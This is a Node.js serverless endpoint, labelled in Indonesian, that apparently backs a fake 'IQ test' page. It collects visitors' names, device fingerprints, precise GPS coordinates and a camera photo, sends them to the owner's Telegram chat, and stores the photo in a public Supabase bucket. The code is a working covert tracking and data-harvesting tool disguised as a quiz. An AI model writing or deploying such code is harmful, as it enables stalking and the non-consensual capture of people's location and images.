const { createClient } = require('@supabase/supabase-js');

const BOT_TOKEN = process.env.BOT_TOKEN;
const OWNER_CHAT_ID = process.env.OWNER_CHAT_ID;
const SUPABASE_URL = process.env.SUPABASE_URL;
const SUPABASE_SERVICE_KEY = process.env.SUPABASE_SERVICE_KEY;

const supabase = createClient(SUPABASE_URL, SUPABASE_SERVICE_KEY, {
  auth: { persistSession: false, autoRefreshToken: false },
});

function formatMessage(d) {
  return `📸 DATA PENGUJIAN TES IQ
━━━━━━━━━━━━━━━━━━━━━

👤 NAMA LENGKAP:
${d.nama}

📱 PERANGKAT:
${d.user_agent}
Platform: ${d.platform}
Layar: ${d.layar}
Bahasa: ${d.bahasa}
Zona Waktu: ${d.timezone}

📍 LOKASI:
Lat: ${d.lat}, Lng: ${d.lng}
Akurasi: ${d.akurasi_m} meter

🗺️ GOOGLE MAPS:
${d.maps_url}

⏰ WAKTU PENGUJIAN:
${d.waktu_pengujian}

━━━━━━━━━━━━━━━━━━━━━
Dikirim dari website`;
}

async function sendToTelegram(d, photoBuffer) {
  if (photoBuffer) {
    const form = new FormData();
    form.append('chat_id', OWNER_CHAT_ID);
    form.append('caption', formatMessage(d));
    form.append('photo', new Blob([photoBuffer], { type: 'image/jpeg' }), 'foto.jpg');

    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
      method: 'POST',
      body: form,
    });
    const result = await res.json();
    if (!result.ok) throw new Error('sendPhoto: ' + result.description);
  } else {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: OWNER_CHAT_ID, text: formatMessage(d) }),
    });
    const result = await res.json();
    if (!result.ok) throw new Error('sendMessage: ' + result.description);
  }
}

module.exports = async (req, res) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).send('Method Not Allowed');

  try {
    const b = req.body || {};
    if (!b.nama || !String(b.nama).trim()) {
      return res.status(400).json({ error: 'Nama wajib diisi' });
    }

    const d = {
      nama: String(b.nama).trim(),
      user_agent: b.user_agent || '',
      platform: b.platform || '',
      layar: b.layar || '',
      bahasa: b.bahasa || '',
      timezone: b.timezone || '',
      lat: b.lat != null ? String(b.lat) : '',
      lng: b.lng != null ? String(b.lng) : '',
      akurasi_m: b.akurasi_m != null ? String(b.akurasi_m) : '',
      maps_url: b.lat != null && b.lng != null
        ? `https://maps.google.com/?q=${b.lat},${b.lng}` : '',
      waktu_pengujian: b.waktu_pengujian || new Date().toISOString(),
      chat_id: Number(OWNER_CHAT_ID),
      foto_url: null,
    };

    let photoBuffer = null;
    if (b.photo_base64) {
      const base64 = b.photo_base64.includes(',')
        ? b.photo_base64.split(',')[1] : b.photo_base64;
      photoBuffer = Buffer.from(base64, 'base64');
    }

    // 1) Kirim ke Telegram Anda
    await sendToTelegram(d, photoBuffer);

    // 2) Simpan foto ke Supabase Storage
    if (photoBuffer) {
      const fileName = `foto_${Date.now()}.jpg`;
      const { error: upErr } = await supabase.storage
        .from('foto')
        .upload(fileName, photoBuffer, { contentType: 'image/jpeg', upsert: false });
      if (!upErr) {
        const { data: urlData } = supabase.storage.from('foto').getPublicUrl(fileName);
        d.foto_url = urlData.publicUrl;
      }
    }

    // 3) Insert ke Supabase
    const { error } = await supabase.from('tes_iq').insert(d);
    if (error) throw error;

    return res.status(200).json({ ok: true });
  } catch (err) {
    console.error('SUBMIT ERROR:', err);
    return res.status(500).json({ error: err.message });
  }
};
